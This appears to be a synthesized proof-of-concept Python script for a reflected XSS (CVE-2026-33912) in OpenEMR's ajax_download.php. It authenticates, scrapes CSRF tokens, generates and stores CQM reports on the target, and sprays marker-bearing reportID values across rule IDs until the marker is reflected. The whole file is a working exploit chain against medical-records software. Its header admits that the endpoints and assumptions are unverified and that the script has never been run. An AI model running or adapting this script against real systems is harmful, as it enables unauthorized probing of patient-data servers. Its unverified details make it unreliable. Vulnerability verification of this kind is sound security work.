#!/usr/bin/env python3
"""
Synthesized PoC for CVE-2026-33912
OpenEMR prior to 8.0.0.3 -- Reflected XSS in ajax_download.php (CWE-79)

Endpoint: /custom/ajax_download.php
Method:   POST
Mechanism: The reportID POST parameter is used to build the QRDA zip file name,
           which is echoed on success without HTML encoding:
               <reportID>_NQF_<ruleID>...

Requirements to reach the sink:
  * a valid csrf_token_form for the session
  * a reportID that resolves to a stored CQM report. The marker is appended to
    a numeric id ("12<marker>"), relying on MySQL numeric coercion for lookup.
    With no stored report the endpoint dies with HTTP 500 and an empty body
    (count(null) TypeError at ajax_download.php:86, seen in the 8.0.0.2 lab
    log), so this PoC first generates CQM reports the way the report page does.
  * a ruleID in that report with at least one matching patient. Otherwise the
    endpoint returns a FAILURE message that only contains the escaped ruleID.
    This PoC does not create patients or encounters.

Session note: the login POST redirects to main/tabs/main.php?token_main=...
Do NOT request tabs/main.php again without that token: OpenEMR then destroys
the session and every later request returns the "timed_out" login redirect.

NOTE: the report generation endpoints and their parameters, the numeric-prefix
lookup, the CSRF token locations and the fallback rule ids are assumptions, not
checked against source. This revision has not been run against a target.

Confirm path ONLY -- detects the XSS via reflection of a unique marker.
It does NOT execute JavaScript or perform any destructive action. It does store
up to two CQM reports on the target, and a successful request makes the server
generate its normal QRDA export file.

Source: https://github.com/openemr/openemr/security/advisories/GHSA-cpph-949w-w79v

Exit codes:
  0 -- XSS confirmed (probe marker reflected in response)
  2 -- exploit ran but XSS not confirmed
  3 -- environment error (network, missing args, auth failure, no CSRF token,
       session lost)
"""
import argparse
import datetime
import os
import re
import sys
import random
import string
from urllib.parse import urljoin

import requests

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


CSRF_PATTERNS = [
    re.compile(r'name=["\']csrf_token_form["\'][^>]*value=["\']([^"\']+)["\']', re.I | re.S),
    re.compile(r'value=["\']([^"\']+)["\'][^>]*name=["\']csrf_token_form["\']', re.I | re.S),
    re.compile(r'csrf_token_js\s*=\s*["\']([^"\']+)["\']', re.I),
    re.compile(r'csrf_token_form["\']?\s*[:=]\s*["\']([^"\']+)["\']', re.I),
]

# Fallback CQM (NQF) codes, used in addition to any found on the report page.
FALLBACK_RULES = ["0421", "0013", "0028a", "0028b", "0041", "0024", "0038",
                  "0043", "0018", "0059", "0061", "0064", "0002", "0101", "0384"]

# CQM report types to generate.
REPORT_TYPES = ["cqm_2014", "cqm_2011"]


def generate_marker():
    suffix = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
    return "<xss_amender_" + suffix + ">"


def extract_csrf(html):
    for pattern in CSRF_PATTERNS:
        m = pattern.search(html)
        if m:
            return m.group(1)
    return None


def session_lost(html):
    """True if the response is OpenEMR's 'session timed out' redirect script."""
    return "top.timed_out = true" in html and "login_screen.php?error=1" in html


def fetch(session, url):
    try:
        return session.get(url, timeout=30, verify=False).text
    except requests.RequestException:
        return ""


def unique(items):
    return list(dict.fromkeys(items))


def create_report(session, target, token, report_type):
    """Generate and store a CQM report; return its id, or None on failure."""
    id_url = urljoin(target + "/", "library/ajax/collect_new_report_id.php")
    run_url = urljoin(target + "/", "library/ajax/execute_cdr_report.php")
    now = datetime.datetime.now()
    begin = now - datetime.timedelta(days=365)
    try:
        resp = session.get(id_url, params={"csrf_token_form": token},
                           timeout=30, verify=False)
        m = re.match(r"\s*(\d+)\s*$", resp.text)
        if resp.status_code != 200 or not m:
            print("[!] No new report id for " + report_type + ": status="
                  + str(resp.status_code) + " body=" + repr(resp.text[:200]))
            return None
        report_id = m.group(1)

        # The request returns once the report has been calculated and stored.
        resp = session.post(run_url, data={
            "csrf_token_form": token,
            "provider": "",
            "type": report_type,
            "date_begin": begin.strftime("%Y-%m-%d %H:%M:%S"),
            "date_target": now.strftime("%Y-%m-%d %H:%M:%S"),
            "plan": "",
            "labs_manual": "0",
            "pat_prov_rel": "primary",
            "execute_report_id": report_id,
        }, timeout=300, verify=False)
    except requests.RequestException as e:
        print("[!] Report generation failed for " + report_type + ": " + str(e))
        return None

    print("[*] Report " + report_id + " (" + report_type + ") generation status="
          + str(resp.status_code) + " body=" + repr(resp.text[:200]))
    if resp.status_code != 200 or session_lost(resp.text):
        return None
    return report_id


def main():
    parser = argparse.ArgumentParser(description="CVE-2026-33912 XSS PoC (confirm only)")
    parser.add_argument("-t", "--target", default=None, help="OpenEMR base URL")
    parser.add_argument("-u", "--user", default="admin", help="Username")
    parser.add_argument("-P", "--password", default=None, help="Password")
    parser.add_argument("--site", default="default", help="Site ID")
    parser.add_argument("-f", "--probe-file", default=None,
                        help="XSS probe payload (default: auto-generated marker)")
    args = parser.parse_args()

    target = args.target or os.environ.get("AMENDER_TARGET", "")
    password = args.password or os.environ.get("AMENDER_PASSWORD", "")
    if not target:
        print("[!] Target required via --target or AMENDER_TARGET env var", file=sys.stderr)
        sys.exit(3)
    if not password:
        print("[!] Password required via --password or AMENDER_PASSWORD env var", file=sys.stderr)
        sys.exit(3)

    target = target.rstrip("/")
    session = requests.Session()

    print("[*] Authenticating to " + target + " as " + args.user)
    login_url = urljoin(target + "/", "interface/main/main_screen.php?auth=login&site=" + args.site)
    login_data = dict(
        new_login_session_management="1",
        authProvider="Default",
        authUser=args.user,
        clearPass=password,
        languageChoice="1",
    )
    try:
        resp = session.post(login_url, data=login_data, timeout=30,
                            allow_redirects=True, verify=False)
    except requests.RequestException as e:
        print("[!] Login request failed: " + str(e), file=sys.stderr)
        sys.exit(3)

    if ("login_screen.php" in resp.url or "Invalid username or password" in resp.text
            or session_lost(resp.text)):
        print("[!] Authentication failed -- redirected to login", file=sys.stderr)
        sys.exit(3)
    if resp.status_code != 200:
        print("[!] Authentication returned HTTP " + str(resp.status_code), file=sys.stderr)
        sys.exit(3)
    print("[+] Authentication successful")

    # Collect a CSRF token and the ids of stored reports. The login redirect
    # already landed on tabs/main.php?token_main=..., so landing_html is that
    # page; re-requesting it without token_main would destroy the session.
    landing_html = resp.text
    results_html = fetch(session, urljoin(target + "/", "interface/reports/report_results.php"))
    cqm_html = fetch(session, urljoin(target + "/", "interface/reports/cqm.php?type=cqm"))

    if session_lost(results_html) or session_lost(cqm_html):
        print("[!] Session was lost after login", file=sys.stderr)
        sys.exit(3)

    token = None
    for html in (cqm_html, results_html, landing_html):
        token = extract_csrf(html)
        if token:
            break
    if not token:
        print("[!] Could not obtain a CSRF token from the session", file=sys.stderr)
        sys.exit(3)
    print("[+] CSRF token obtained")

    report_ids = unique(re.findall(r"report_id=(\d+)", results_html))[:10]
    if report_ids:
        print("[*] Stored report ids: " + ", ".join(report_ids))
    else:
        print("[*] No stored reports listed; generating CQM reports")
        for report_type in REPORT_TYPES:
            new_id = create_report(session, target, token, report_type)
            if new_id:
                report_ids.append(new_id)
        if not report_ids:
            report_ids = [str(i) for i in range(1, 6)]
            print("[*] No report generated; trying ids " + ", ".join(report_ids))

    marker = args.probe_file if args.probe_file else generate_marker()
    # The marker becomes part of a file name on the server, where "/" would be
    # a directory separator. Also try an equivalent marker without it.
    markers = unique([marker, marker.replace("/", " ")])
    print("[*] Using XSS probe marker(s): " + ", ".join(markers))

    vuln_url = urljoin(target + "/", "custom/ajax_download.php?site=" + args.site)
    headers = {
        "Content-Type": "application/x-www-form-urlencoded",
        "Referer": urljoin(target + "/", "interface/reports/cqm.php"),
        "X-Requested-With": "XMLHttpRequest",
    }

    print("[*] Sending XSS probes to " + vuln_url)
    body = ""
    encoded_seen = False
    for report_id in report_ids:
        report_html = fetch(session, urljoin(
            target + "/", "interface/reports/cqm.php?report_id=" + report_id))
        page_rules = unique(re.findall(r"\b(0\d{3}[a-z]?)\b", report_html))
        print("[*] Report " + report_id + " rule ids on page: "
              + (", ".join(page_rules[:40]) or "none"))
        for rule_id in unique(page_rules + FALLBACK_RULES)[:40]:
            for probe in markers:
                post_data = {
                    "csrf_token_form": token,
                    "reportID": report_id + probe,
                    "ruleID": rule_id,
                    "counter": "1",
                    "provider_id": "",
                }
                try:
                    resp = session.post(vuln_url, data=post_data, headers=headers,
                                        timeout=60, verify=False)
                except requests.RequestException as e:
                    print("[!] Exploit request failed: " + str(e), file=sys.stderr)
                    sys.exit(3)

                body = resp.text
                if session_lost(body):
                    print("[!] Session was lost before the probe reached the endpoint",
                          file=sys.stderr)
                    sys.exit(3)
                if probe in body:
                    print("[*] reportID prefix=" + report_id + " ruleID=" + rule_id
                          + " status=" + str(resp.status_code))
                    print("----- RESPONSE BODY -----")
                    print(body[:2000])
                    print("----- END RESPONSE -----")
                    print("[+] CONFIRMED: XSS in reportID parameter -- marker reflected: "
                          + probe)
                    sys.exit(0)
                if probe.replace("<", "&lt;").replace(">", "&gt;") in body:
                    encoded_seen = True

    print("[*] Last response status: " + str(resp.status_code) + ", length: "
          + str(len(body)) + " chars")
    print("----- RESPONSE BODY -----")
    print(body[:2000])
    if len(body) > 2000:
        print("[... truncated ...]")
    print("----- END RESPONSE -----")

    if encoded_seen:
        print("[-] Marker found but HTML-encoded -- XSS mitigated")
        sys.exit(2)

    print("[-] Probe marker not found in any response -- XSS not confirmed")
    print("[-] HTTP 500 with an empty body: the report id has no stored CQM data")
    print("[-] FAILURE message: the report has no matching patients; the target "
          "needs patients with encounters in the last year")
    sys.exit(2)


if __name__ == "__main__":
    main()
